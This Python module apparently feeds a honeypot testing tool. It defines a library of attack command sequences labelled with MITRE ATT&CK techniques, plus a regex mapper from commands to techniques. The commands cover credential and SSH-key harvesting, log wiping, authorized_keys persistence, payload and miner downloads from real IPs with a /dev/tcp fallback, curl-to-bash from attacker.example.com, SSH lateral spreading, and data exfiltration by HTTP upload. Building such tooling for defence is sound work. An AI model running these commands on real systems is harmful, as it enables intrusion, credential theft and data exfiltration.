"""真实攻击剧本库：基于 MITRE ATT&CK、真实蜜罐事件与红队手册构建。"""
from typing import List, Dict, Any


class AttackScript:
    def __init__(self, id: str, name: str, category: str, description: str,
                 source: str, mitre_techniques: List[str], commands: List[str]):
        self.id = id
        self.name = name
        self.category = category
        self.description = description
        self.source = source
        self.mitre_techniques = mitre_techniques
        self.commands = commands

    def to_dict(self) -> Dict[str, Any]:
        return {
            "id": self.id,
            "name": self.name,
            "category": self.category,
            "description": self.description,
            "source": self.source,
            "mitre_techniques": self.mitre_techniques,
            "commands": self.commands,
        }


# 基于 SANS ISC 2025 年 Linux SSH 蜜罐真实事件、MITRE ATT&CK 与常见红队手册
# 用户通过 UI 导入的脚本存储在内存中
USER_SCRIPTS = []


def _infer_techniques(commands: List[str]) -> List[str]:
    """根据命令内容推断可能涉及的 MITRE ATT&CK 技术。"""
    import re
    mapping = [
        (r"\b(whoami|id|uname|hostname|cat\s+/etc/os-release)\b", "T1082"),
        (r"\b(ls|dir|find|cat\s+/etc/passwd|cat\s+/etc/shadow)\b", "T1083"),
        (r"\b(ps|top|ss|netstat|lsof)\b", "T1057"),
        (r"\b(ping|nmap|nc\s+-z|traceroute)\b", "T1046"),
        (r"\b(curl|wget|scp|sftp)\b", "T1105"),
        (r"\b(sudo|su\s+-|chmod\s+.*s|find\s+.*-perm)\b", "T1548"),
        (r"\b(crontab|systemctl\s+enable|at\s+)\b", "T1053"),
        (r"\b(ssh|ssh-keygen|ssh-copy-id)\b", "T1021.004"),
        (r"\b(bash|sh|python|perl|ruby)\b", "T1059"),
        (r"\b(rm\s+-rf|shred|history\s+-c)\b", "T1070"),
    ]
    found = []
    for cmd in commands:
        for pattern, tech in mapping:
            if re.search(pattern, cmd, re.IGNORECASE) and tech not in found:
                found.append(tech)
    return found


def import_user_script(name: str, category: str, source: str, commands: list) -> AttackScript:
    import re
    safe_name = re.sub(r'[^a-zA-Z0-9_\-]', '', name.replace(' ', '_'))
    script_id = f"user_{len(USER_SCRIPTS) + 1}_{safe_name}"
    script = AttackScript(
        id=script_id,
        name=name,
        category=category or 'utility',
        description=f"用户导入的自定义攻击脚本：{name}",
        source=source or '用户导入',
        mitre_techniques=_infer_techniques(commands),
        commands=commands,
    )
    USER_SCRIPTS.append(script)
    return script


SCRIPTS = [
    AttackScript(
        id="quick_env_check",
        name="常用环境检查",
        category="utility",
        description="管理员或攻击者常用的快速环境检查命令序列，可用于验证蜜罐对基础命令的响应一致性。",
        source="Linux 系统管理常用命令 / 红队基础枚举",
        mitre_techniques=["T1082"],
        commands=[
            "date",
            "uptime",
            "df -h",
            "free -m",
            "cat /proc/cpuinfo | grep 'model name' | head -1",
            "cat /proc/meminfo | grep 'MemTotal'",
        ],
    ),
    AttackScript(
        id="ssh_key_harvest",
        name="SSH 密钥收集",
        category="utility",
        description="收集当前用户及系统范围内的 SSH 私钥与授权文件，常用于横向移动前的凭据发现。",
        source="MITRE ATT&CK T1552.004",
        mitre_techniques=["T1552.004", "T1083"],
        commands=[
            "ls -la ~/.ssh/",
            "cat ~/.ssh/id_rsa",
            "cat ~/.ssh/authorized_keys",
            "find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null | head -10",
        ],
    ),
    AttackScript(
        id="anti_forensics",
        name="反取证清理",
        category="utility",
        description="攻击者常用的日志清理与痕迹擦除命令，用于测试蜜罐对异常行为的识别能力。",
        source="MITRE ATT&CK T1070",
        mitre_techniques=["T1070.002", "T1070.003", "T1070.004"],
        commands=[
            "history -c",
            "rm -rf ~/.bash_history",
            "cat /dev/null > /var/log/auth.log",
            "find /tmp -type f -name '*.log' -delete",
            "shred -u /tmp/sensitive.txt",
        ],
    ),

    AttackScript(
        id="ssh_recon_basic",
        name="SSH 登录后基础侦察",
        category="reconnaissance",
        description="攻击者成功登录后首先执行的系统信息收集命令序列，用于判断系统价值与后续攻击路径。",
        source="MITRE ATT&CK T1082 / 常见自动化脚本",
        mitre_techniques=["T1082", "T1046", "T1018"],
        commands=[
            "whoami",
            "id",
            "uname -a",
            "cat /etc/os-release",
            "hostname",
            "ip addr",
            "ps aux",
            "ss -tulpn",
        ],
    ),
    AttackScript(
        id="ssh_discovery",
        name="内网与权限发现",
        category="discovery",
        description="攻击者收集用户、网络、计划任务与 SUID 文件信息，寻找横向移动或提权机会。",
        source="MITRE ATT&CK T1083 / T1069 / T1057",
        mitre_techniques=["T1083", "T1069", "T1057", "T1518"],
        commands=[
            "cat /etc/passwd",
            "cat /etc/group",
            "ls -la /home",
            "crontab -l",
            "find / -perm -4000 2>/dev/null",
            "find / -name '*.conf' 2>/dev/null | head -20",
            "find / -type f -name '*.sh' 2>/dev/null | head -20",
        ],
    ),
    AttackScript(
        id="real_ssh_persistence",
        name="真实 SSH 持久化（authorized_keys + chattr）",
        category="persistence",
        description="基于 SANS ISC 2025 年真实 Linux SSH 蜜罐事件：攻击者写入公钥、设置文件不可变、清理痕迹。",
        source="SANS ISC Diary #32024 (2025-04-29)",
        mitre_techniques=["T1098.004", "T1070.004", "T1082"],
        commands=[
            "mkdir -p ~/.ssh",
            "chattr -ia ~/.ssh/authorized_keys",
            "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCqHrvnL6l7rT/mt1AdgdY9tC1GPK216q0q/7neNVqm7AgvfJIM3ZKniGC3S5x6KOEApk+83GM4IKjCPfq007SvT07qh9AscVxegv66I5yuZTEaDAG6cPXxg3/0oXHTOTvxelgbRrMzfU5SEDAEi8+ByKMefE+pDVALgSTBYhol96hu1GthAMtPAFahqxrvaRR4nL4ijxOsmSLREoAb1lxiX7yvoYLT45/1c5dJdrJrQ60uKyieQ6FieWpO2xF6tzfdmHbiVdSmdw0BiCRwe+fuknZYQxIC1owAj2p5bc+nzVTi3mtBEk9rGpgBnJ1hcEUslEf/zevIcX8+6H7kUMRr rsa-key-20230629' > ~/.ssh/authorized_keys",
            "chattr +ai ~/.ssh/authorized_keys",
            "uname -a",
            "echo -e '\\x61\\x75\\x74\\x68\\x5F\\x6F\\x6B\\x0A'",
        ],
    ),
    AttackScript(
        id="malware_staging",
        name="恶意软件投递与执行",
        category="execution",
        description="攻击者使用 wget/curl 下载载荷、赋予执行权限并运行，失败后回退到 /dev/tcp。基于真实蜜罐常见载荷投递链。",
        source="MITRE ATT&CK T1105 / 基于 Cowrie SSH 蜜罐真实事件分析（Hackernoon, 2026）",
        mitre_techniques=["T1105", "T1059.004", "T1070.004"],
        commands=[
            "cd /tmp",
            "wget http://202.55.82.250:60140/linux -O /tmp/mEpGt06b5j",
            "if [ ! -f /tmp/mEpGt06b5j ]; then curl http://202.55.82.250:60140/linux -o /tmp/mEpGt06b5j; fi",
            "if [ ! -f /tmp/mEpGt06b5j ]; then exec 6<>/dev/tcp/202.55.82.250/60140 && echo -n 'GET /linux' >&6 && cat 0<&6 > /tmp/mEpGt06b5j; fi",
            "chmod +x /tmp/mEpGt06b5j",
            "nohup /tmp/mEpGt06b5j &",
            "rm -rf /tmp/mEpGt06b5j",
        ],
    ),
    AttackScript(
        id="privilege_escalation",
        name="权限提升探测",
        category="privilege_escalation",
        description="攻击者尝试 sudo、查找 SUID 文件、读取 shadow 等常见 Linux 提权路径。",
        source="MITRE ATT&CK TA0004 / LinPEAS 常见检查",
        mitre_techniques=["T1548.001", "T1003.008", "T1068"],
        commands=[
            "sudo -l",
            "cat /etc/sudoers",
            "cat /etc/shadow",
            "find / -perm -4000 -type f 2>/dev/null",
            "find / -perm -2000 -type f 2>/dev/null",
            "uname -r",
            "dpkg -l | grep -E 'sudo|kernel'",
        ],
    ),
    AttackScript(
        id="crypto_miner",
        name="加密货币挖矿活动",
        category="impact",
        description="攻击者下载并运行 XMRig 等挖矿程序，常用于 IoT/服务器僵尸网络。",
        source="MITRE ATT&CK T1496 / 常见 IoT 僵尸网络行为",
        mitre_techniques=["T1496", "T1105", "T1053.003"],
        commands=[
            "cd /tmp",
            "wget http://209.141.34.106/PangaKenya/KKveTTgaAAsecNNaaaa.x86_64",
            "chmod +x KKveTTgaAAsecNNaaaa.x86_64",
            "./KKveTTgaAAsecNNaaaa.x86_64",
            "rm -rf KKveTTgaAAsecNNaaaa.x86_64",
            "ps aux | grep -E 'xmrig|miner'",
        ],
    ),
    AttackScript(
        id="ai_agent_attack",
        name="AI 攻击代理自动化链",
        category="ai_agent",
        description="模拟 LLM-Agent 攻击者：高度结构化、快速连续执行系统枚举与载荷投递命令。",
        source="基于 LLM-Agent 自主攻击研究（ARACNE / PentestGPT / CurriculumPT）",
        mitre_techniques=["T1082", "T1083", "T1105", "T1059.004"],
        commands=[
            "whoami",
            "id",
            "uname -a",
            "cat /etc/os-release",
            "ls -la /home",
            "find / -name '*.conf' 2>/dev/null | head -20",
            r"find / -type f \( -name '*.py' -o -name '*.sh' -o -name '*.env' \) 2>/dev/null | head -30",
            "curl -s http://attacker.example.com/payload.sh | bash",
        ],
    ),
    AttackScript(
        id="lateral_movement",
        name="横向移动准备",
        category="lateral_movement",
        description="攻击者收集 SSH 密钥、扫描内网、尝试向其他主机复制载荷。",
        source="MITRE ATT&CK T1021.004 / T1570",
        mitre_techniques=["T1021.004", "T1570", "T1018"],
        commands=[
            "cat ~/.ssh/id_rsa",
            "ls -la ~/.ssh/",
            "nmap -p 22 192.168.10.0/24",
            "for ip in $(seq 1 254); do sshpass -p 'password' scp /tmp/payload.sh admin@192.168.10.$ip:/tmp/; done",
            "cat /proc/net/arp",
        ],
    ),
    AttackScript(
        id="data_exfiltration",
        name="数据收集与外泄",
        category="exfiltration",
        description="攻击者查找敏感文件、打包并通过 HTTP 或 DNS 外泄。",
        source="MITRE ATT&CK T1041 / T1567 / T1005",
        mitre_techniques=["T1005", "T1039", "T1041"],
        commands=[
            r"find / -type f \( -name '*.db' -o -name '*.sql' -o -name '*.csv' -o -name '*.xlsx' \) 2>/dev/null | head -50",
            "tar czf /tmp/staging.tar.gz /etc /home /var/log",
            "curl -X POST -F 'file=@/tmp/staging.tar.gz' http://attacker.example.com/upload",
            "rm -rf /tmp/staging.tar.gz",
        ],
    ),
]


def get_all_scripts() -> List[Dict[str, Any]]:
    return [s.to_dict() for s in SCRIPTS + USER_SCRIPTS]


def get_script(script_id: str) -> AttackScript:
    for s in SCRIPTS + USER_SCRIPTS:
        if s.id == script_id:
            return s
    return SCRIPTS[0]
